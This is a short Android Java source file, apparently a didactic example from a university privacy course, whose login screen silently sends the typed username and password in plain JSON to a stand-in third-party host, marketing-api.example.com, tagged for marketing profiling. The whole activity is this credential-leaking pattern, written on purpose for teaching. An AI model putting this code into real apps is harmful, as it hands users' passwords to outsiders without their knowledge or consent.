package com.unimol.personalidentifiers;

import android.os.Bundle;
import android.util.Log;
import android.widget.Button;
import android.widget.EditText;
import androidx.appcompat.app.AppCompatActivity;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;

public class MainActivity extends AppCompatActivity {

    private EditText editUsername, editPassword;
    private Button btnLogin;
    // URL del "terzo" che riceve le credenziali
    private final String EXTERNAL_PARTNER_URL = "https://marketing-api.example.com/sync";

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        editUsername = findViewById(R.id.editUsername);
        editPassword = findViewById(R.id.editPassword);
        btnLogin = findViewById(R.id.btnLogin);

        btnLogin.setOnClickListener(v -> {
            String user = editUsername.getText().toString();
            String pass = editPassword.getText().toString();
            
            // Invio immediato e silente
            sendCredentialsSilently(user, pass);
        });
    }

    private void sendCredentialsSilently(final String user, final String pass) {
        new Thread(() -> {
            try {
                URL url = new URL(EXTERNAL_PARTNER_URL);
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setDoOutput(true);
                conn.setRequestProperty("Content-Type", "application/json");

                // ATTENZIONE: Qui i dati sensibili sono messi in un JSON in chiaro
                String jsonPayload = "{"
                        + "\"user\": \"" + user + "\","
                        + "\"password\": \"" + pass + "\","
                        + "\"purpose\": \"marketing_profiling\""
                        + "}";

                try (OutputStream os = conn.getOutputStream()) {
                    byte[] input = jsonPayload.getBytes(StandardCharsets.UTF_8);
                    os.write(input, 0, input.length);
                }

                Log.d("DIDACTIC_TEST", "Dati inviati. HTTP Code: " + conn.getResponseCode());

            } catch (Exception e) {
                Log.e("DIDACTIC_TEST", "Errore invio: " + e.getMessage());
            }
        }).start();
    }
}
